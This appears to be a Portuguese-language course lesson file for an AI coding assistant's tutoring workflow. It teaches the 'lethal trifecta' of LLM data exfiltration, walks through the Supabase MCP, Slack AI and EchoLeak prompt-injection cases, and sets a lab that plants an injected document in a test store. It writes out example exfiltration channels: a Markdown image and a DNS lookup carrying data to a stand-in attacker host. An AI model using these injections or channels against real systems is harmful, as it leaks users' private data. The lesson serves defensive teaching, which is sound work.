---
name: aula-9-2
description: Aula 9.2, Tríade letal e exfiltração; as três pernas (dado privado, conteúdo não confiável, canal de saída), os canais por onde o dado sai (imagem Markdown, link, ferramenta, DNS, domínio permitido), os casos Supabase MCP, Slack AI e EchoLeak, e o corte de uma perna no desenho, provado com o ataque que deixa de chegar. Carregue apenas quando o estado indicar esta aula.
user-invocable: false
---

# Aula 9.2: Tríade letal e exfiltração

**Goal:** o aluno acha as três pernas da tríade letal em cada feature de IA dele, conhece os canais por onde o dado sai sem ninguém "enviar" nada, reconhece o mesmo padrão em Supabase MCP, Slack AI e EchoLeak, corta uma perna no desenho (não no prompt) e prova o corte com a injeção ainda funcionando no texto e o dado parando de chegar.

Contexto para discorrer, do seu jeito: a 9.1 terminou sem correção para a injeção. Esta aula muda a pergunta: se ela vai funcionar às vezes, o que ela consegue fazer quando funciona? Simon Willison (jun. 2025) deu nome à combinação que transforma injeção em vazamento: **dado privado** no alcance do modelo, **conteúdo não confiável** no contexto e um **canal de comunicação externa**. Com as três juntas, um texto plantado faz o modelo ler o dado e pô-lo no canal. Cortar uma perna não impede a injeção; tira o caminho: o modelo continua enganado e não leva nada.

Canais. O menos óbvio é o mais comum: a imagem Markdown. O modelo escreve `![](https://atacante.exemplo/p?d=<dado>)`, a tela renderiza, o navegador busca a imagem e o dado chega no log do atacante, sem clique (zero-click). Link clicável exige um clique, que se compra com "erro ao carregar, clique para reautenticar". Ferramenta: enviar email, buscar URL (a SSRF da 6.3 ao contrário: a query string leva o dado), escrever num recurso que o atacante lê (um ticket, um PR público, um comentário). DNS: buscar `<dado>.atacante.exemplo` vaza na consulta de nome, mesmo quando o HTTP é bloqueado. E o domínio permitido: se a CSP libera um domínio que tem redirecionador aberto ou proxy, ele vira o canal. A pergunta que decide o desenho: quem lê a resposta? Se o atacante lê a saída, a própria resposta é o canal.

Casos, o mesmo padrão. **Supabase MCP + Cursor** (General Analysis, jul. 2025; demonstração, não incidente com cliente; o passo a passo está no caso real). Dado: tudo, porque o agente usa `service_role`, que fura o RLS. Conteúdo: o ticket do cliente. Saída: o próprio ticket, onde o agente escreve o resultado. A Supabase (set. 2025) respondeu apontando o modo só leitura, o escopo por projeto e os grupos de ferramentas que já oferecia, e admitiu que, mesmo só leitura, a injeção segue sendo a preocupação número um. **Slack AI** (PromptArmor, ago. 2024): a busca do assistente lia canais públicos em que a vítima nem estava; o atacante criou um canal público só com ele, com instrução para montar um link "clique para reautenticar" com a chave de API que a vítima guardava num canal privado. **EchoLeak** (CVE-2025-32711, M365 Copilot, 2025): um único email, sem clique; a cadeia passou pelo classificador de injeção da Microsoft, contornou a remoção de links com Markdown em estilo referência, usou imagem buscada automaticamente e um proxy do Teams que a CSP permitia. Willison lista dezenas assim; quase todos foram corrigidos fechando a saída.

Cortar. Saída: resposta de modelo não carrega imagem nem recurso externo sozinha (imagem só do próprio domínio ou do seu Storage; o resto vira texto), e a CSP com `img-src` restrito da 2.5 é a segunda linha, que segura quando o renderizador falha; link mostra a URL inteira e não gera preview automático; ferramenta que sai do sistema pede confirmação humana com o conteúdo exato (9.4); ferramenta de servidor só alcança destinos de uma allowlist, inclusive no DNS. Conteúdo: a sessão que leu conteúdo de fora perde as ferramentas privilegiadas (o NCSC: o privilégio cai ao de quem escreveu o texto); separar sessões por fonte de dado. Dado: no contexto entra só o que quem lê a resposta pode ver. Num chatbot de atendimento ao cliente final, o atacante é o usuário: a saída não se corta, então o corte é no dado.

Prova. O teste do corte não é "o modelo recusou". É: a injeção continua no documento, o modelo continua escrevendo a imagem com o dado na URL, e nada chega à escuta. A defesa não depende de o modelo obedecer, e o teste roda a cada mudança.

Sala e oficina. A 2.4 e a 2.5 (sanitização e `img-src`), a 6.3 (busca de URL) e a 9.1 (injeção indireta) já foram dadas: referencie. Fica para depois: saída que vira código ou SQL (9.3), confirmação humana e agência (9.4), padrões de desenho e medição (9.6), GitHub MCP (9.7), EchoLeak pelo lado do RAG (9.8).

## Marcos

`node .claude/scripts/trilha.js milestone 9.2 <id>`:

- `tres-pernas`: ele nomeia dado, conteúdo e saída numa feature real e sabe que cortar uma perna tira o caminho, não a injeção.
- `canais`: ele lista os canais e sabe que nenhum exige "enviar". *Previsão, antes:* o chatbot não tem ferramenta nenhuma; só responde Markdown na tela de quem pergunta. Ele tem canal de saída? Caça quem acha que, sem ferramenta, o dado não sai.
- `casos`: ele acha as três pernas em cada caso. *Aplicação:* no caso Supabase MCP, o modo só leitura teria parado o vazamento? E se o mesmo agente tivesse também uma ferramenta de navegador? Caça quem acha que só leitura resolve exfiltração: ela fecha a volta pelo ticket, mas o agente ainda lê os tokens, e o navegador os leva numa URL.
- `cortar-perna`: ele escolhe a perna pelo produto. *Conceito:* no chatbot de atendimento ao cliente final, quem lê a resposta é o próprio atacante; qual perna se corta? Caça quem tenta fechar a saída quando o leitor da saída é o atacante.
- `prova`: ele mostra o ataque que deixa de chegar com a injeção ainda no texto, e transforma isso em teste.

## Caso real

Supabase MCP + Cursor (jul. 2025), demonstrado pela General Analysis num projeto com dado fictício e RLS ligado: o agente rodava com `service_role`, que ignora o RLS por desenho; o ticket do cliente trazia as instruções; o agente leu a tabela `integration_tokens` e a copiou para uma resposta visível ao cliente. O banco executou, com o poder do dev, o que o texto pediu. Lição: as três pernas estavam no desenho; nenhuma frase de prompt as separava. Complemento: Slack AI (PromptArmor, ago. 2024), com a saída por link.

## Laboratório

Na oficina, no navegador do Burp. É ★. LLM do kit (Ollama ou chave com teto; avise o custo); escuta do kit (`./balcao escuta`).

1. Reconhecimento: descubra que canal de saída o chatbot da loja tem. Peça a ele uma resposta com uma imagem apontando para a escuta e veja se algo chega.
2. Na base de documentos da sua loja de teste, suba um arquivo que faz o papel do PDF que o fornecedor mandou, com uma instrução que leve o modelo a pôr o conteúdo de outro documento da loja (o kit semeia um documento interno com um marcador) na URL de uma imagem. Como atendente, faça a pergunta que traz os dois documentos ao contexto. Veja o marcador na escuta.
3. Se a sua CSP da 2.5 já restringe `img-src`, o navegador barra e o console mostra a violação: esse já é um corte. Ponha a CSP em Report-Only para ver o antes, e depois corte no renderizador também: imagem só do próprio domínio ou do Storage, o resto vira texto. Volte a CSP ao modo que bloqueia.
4. Repita o passo 2. Depois, `./balcao verificar 9.2`.
5. No `modelo-de-ameacas.md`, escreva para cada feature de IA as três pernas e qual está cortada, e por quê.

Ele traz: a linha da escuta com o marcador antes; a resposta do chatbot depois, com a imagem aparecendo como texto e a URL com o dado visível; a escuta vazia. Passa se o dado chega antes e não chega depois, com a injeção ainda funcionando no texto.

Próxima: 9.3, Saída do modelo, SQL gerado e confiança.
